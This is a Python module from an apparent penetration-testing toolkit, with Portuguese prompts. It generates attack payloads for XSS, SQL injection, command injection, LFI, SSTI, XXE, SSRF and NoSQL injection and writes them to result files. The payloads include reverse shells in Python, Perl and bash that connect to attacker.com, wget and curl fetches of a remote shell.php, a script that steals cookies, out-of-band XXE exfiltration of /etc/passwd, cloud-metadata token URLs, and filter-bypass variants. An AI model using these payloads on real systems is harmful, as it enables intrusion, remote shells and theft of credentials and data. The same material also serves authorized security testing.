import os
import json
from datetime import datetime
from modules.utils import create_domain_structure

def generate_xss_payloads():
    """Gera payloads para XSS"""
    basic = [
        '<script>alert("XSS")</script>',
        '<img src=x onerror=alert("XSS")>',
        '<svg onload=alert("XSS")>',
        '"onmouseover="alert(\'XSS\')"',
        '<script>fetch("http://attacker.com?cookie="+document.cookie)</script>'
    ]
    
    advanced = [
        '<img src=x oneonerrorrror=alert("XSS")>',
        '<svg><script>alert("XSS")</script></svg>',
        '<body onload=alert("XSS")>',
        '<input autofocus onfocus=alert("XSS")>',
        '<video><source onerror=alert("XSS")>'
    ]
    
    bypass = [
        '<scr<script>ipt>alert("XSS")</scr</script>ipt>',
        '<script>eval(String.fromCharCode(97,108,101,114,116,40,34,88,83,83,34,41))</script>',
        '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">',
        '<svg><animate onbegin=alert("XSS") attributeName=x dur=1s>',
        '"><img src=x onerror=alert("XSS")><"'
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_sqli_payloads():
    """Gera payloads para SQL Injection"""
    basic = [
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "admin'--",
        "' OR '1'='1'#"
    ]
    
    advanced = [
        "' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(user,':',password) FROM users--",
        "' AND 1=0 UNION ALL SELECT NULL,NULL,table_name FROM information_schema.tables--",
        "' AND 1=0 UNION ALL SELECT NULL,NULL,column_name FROM information_schema.columns WHERE table_name='users'--",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(user,':',password,FLOOR(RAND(0)*2))x FROM users GROUP BY x)a)--",
        "' AND ExtractValue(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))--"
    ]
    
    bypass = [
        "' UnIoN SeLeCt 1,2,3--",
        "/**/UnIoN/**/SeLeCt/**/1,2,3--",
        "' /*!50000UnIoN*/ /*!50000SeLeCt*/ 1,2,3--",
        "' +UnIoN+SeLeCt+1,2,3--",
        "' %55nIoN %53eLeCt 1,2,3--"
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_rce_payloads():
    """Gera payloads para Remote Code Execution"""
    basic = [
        ";ls",
        "& whoami",
        "| cat /etc/passwd",
        "; id",
        "& ping -c 1 attacker.com"
    ]
    
    advanced = [
        "`wget http://attacker.com/shell.php`",
        "$(curl http://attacker.com/shell.php)",
        ";python -c 'import socket,subprocess;s=socket.socket();s.connect((\"attacker.com\",4444));subprocess.call([\"/bin/sh\",\"-i\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'",
        "|bash -i >& /dev/tcp/attacker.com/4444 0>&1",
        ";perl -e 'use Socket;$i=\"attacker.com\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
    ]
    
    bypass = [
        "w'h'o'am'i",
        "w\"h\"o\"am\"i",
        "w\\ho\\am\\i",
        "%0als",
        "cat${IFS}/etc/passwd"
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_lfi_payloads():
    """Gera payloads para Local File Inclusion"""
    basic = [
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "php://filter/convert.base64-encode/resource=index.php"
    ]
    
    advanced = [
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//....//....//etc/passwd",
        "../../../etc/passwd%00",
        "php://filter/convert.base64-encode/resource=../../../etc/passwd",
        "expect://ls"
    ]
    
    bypass = [
        "..././..././..././etc/passwd",
        ".%2e/.%2e/.%2e/.%2e/etc/passwd",
        "%252e%252e%252fetc%252fpasswd",
        "/var/www/../../etc/passwd",
        "php:expect://ls"
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_ssti_payloads():
    """Gera payloads para Server-Side Template Injection"""
    basic = [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "#{7*7}",
        "{7*7}"
    ]
    
    advanced = [
        "{{config.__class__.__init__.__globals__['os'].popen('ls').read()}}",
        "${T(java.lang.Runtime).getRuntime().exec('ls')}",
        "<%= system('ls') %>",
        "#{system('ls')}",
        "{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('ls')|attr('read')()}}"
    ]
    
    bypass = [
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "${T(java.lang.System).getenv()}",
        "<%= File.open('/etc/passwd').read %>",
        "#{session.inspect}",
        "{{config.__class__.__init__.__globals__}}"
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_xxe_payloads():
    """Gera payloads para XML External Entity"""
    basic = [
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/hostname">]><data>&file;</data>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///proc/version">]><data>&file;</data>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><test>&xxe;</test>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///c:/windows/win.ini">]><root>&test;</root>'
    ]
    
    advanced = [
        '<!DOCTYPE test [<!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://attacker.com/?x=%file;\'>"> %eval; %exfil;]>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://attacker.com/?x=%file;\'>">%eval;%exfil;]>',
        '<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">%remote;]>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "expect://ls">]><data>&file;</data>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "gopher://attacker.com:1234/_PAYLOAD">]><test>&xxe;</test>'
    ]
    
    bypass = [
        '<!DOCTYPE test [ <!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % all "<!ENTITY send SYSTEM \'http://attacker.com/?%file;\'>">%all;]>',
        '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk">%init;]><test><foo>%26send;</foo></test>',
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE test [<!ENTITY % payload SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">%payload;]>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "jar:file:///etc/passwd!/">]><root>&test;</root>'
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_ssrf_payloads():
    """Gera payloads para Server-Side Request Forgery"""
    basic = [
        "http://127.0.0.1/admin",
        "http://localhost/admin",
        "http://[::1]/admin",
        "http://0.0.0.0/admin",
        "http://127.1/admin"
    ]
    
    advanced = [
        "http://169.254.169.254/latest/meta-data/",
        "http://instance-data/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://169.254.169.254/latest/user-data/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
    ]
    
    bypass = [
        "http://127.1.1.1:80\@127.2.2.2:80/",
        "http://127.1.1.1:80\@@127.2.2.2:80/",
        "http://127.1.1.1:80:\@@127.2.2.2:80/",
        "http://127.1.1.1:80#\@127.2.2.2:80/",
        "http://0177.0.0.1/"
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def generate_nosql_payloads():
    """Gera payloads para NoSQL Injection"""
    basic = [
        '{"username": {"$ne": null}, "password": {"$ne": null}}',
        '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
        '{"username": {"$regex": "admin"}, "password": {"$ne": null}}',
        '{"username": "admin", "password": {"$regex": ".*"}}',
        '{"$where": "function() { return true; }"}'
    ]
    
    advanced = [
        '{"$or": [{"username": "admin"}, {"username": {"$regex": "adm", "$options": "i"}}]}',
        '{"username": {"$in": ["admin", "administrator", "root"]}}',
        '{"username": {"$regex": "^admin"}, "password": {"$exists": true}}',
        '{"$where": "this.password.match(/.*/)"}',
        '{"username": {"$elemMatch": {"$eq": "admin"}}}'
    ]
    
    bypass = [
        "true, $where: '1 == 1'",
        '{"username": {"$regex": "(?i)admin"}}',
        "username[$ne]=admin&password[$ne]=",
        '{"username": {"$not": {"$eq": "invalid"}}}',
        '{"$where": "return true"}'
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "bypass": bypass
    }

def save_payloads(payload_type, payloads):
    """Salva os payloads em arquivos"""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    base_dir = os.path.join("results", "payloads", payload_type)
    os.makedirs(base_dir, exist_ok=True)
    
    for category, payload_list in payloads.items():
        filename = f"{category}_payloads.txt"
        filepath = os.path.join(base_dir, filename)
        
        with open(filepath, "w", encoding="utf-8") as f:
            f.write(f"# {payload_type.upper()} - {category.title()} Payloads\n")
            f.write(f"# Generated at: {timestamp}\n\n")
            for payload in payload_list:
                f.write(f"{payload}\n")
        
        print(f"✅ {category.title()} payloads salvos em: {filepath}")

def run():
    """Função principal que executa o módulo de geração de payloads"""
    print("\n🔨 Gerador de Payloads")
    print("=" * 50)
    print("\n📝 Este módulo gera payloads para diferentes tipos de vulnerabilidades.")
    print("   Os payloads serão salvos em results/payloads/ para uso posterior.\n")
    
    payload_types = {
        "1": ("Cross-Site Scripting (XSS)", "xss", generate_xss_payloads),
        "2": ("SQL Injection (SQLi)", "sqli", generate_sqli_payloads),
        "3": ("Remote Code Execution (RCE)", "rce", generate_rce_payloads),
        "4": ("Local File Inclusion (LFI)", "lfi", generate_lfi_payloads),
        "5": ("Server-Side Template Injection (SSTI)", "ssti", generate_ssti_payloads),
        "6": ("XML External Entity (XXE)", "xxe", generate_xxe_payloads),
        "7": ("Server-Side Request Forgery (SSRF)", "ssrf", generate_ssrf_payloads),
        "8": ("NoSQL Injection", "nosql", generate_nosql_payloads)
    }
    
    print("🔨 Tipos de Payloads Disponíveis:")
    for key, (name, _, _) in payload_types.items():
        print(f"{key}. {name}")
    print("0. Voltar ao menu principal\n")
    
    try:
        option = input("Escolha uma opção (0-8): ").strip()
        
        if option == "0":
            return
            
        if option not in payload_types:
            print("❌ Opção inválida!")
            return
            
        name, type_dir, generator = payload_types[option]
        print(f"\n📝 Gerando payloads para {name}...")
        
        payloads = generator()
        save_payloads(type_dir, payloads)
        
        print(f"\n✅ Todos os payloads foram gerados e salvos em: results/payloads/{type_dir}/")
        
    except KeyboardInterrupt:
        print("\n\n⚠️ Operação cancelada pelo usuário.")
    except Exception as e:
        print(f"\n❌ Erro: {str(e)}")
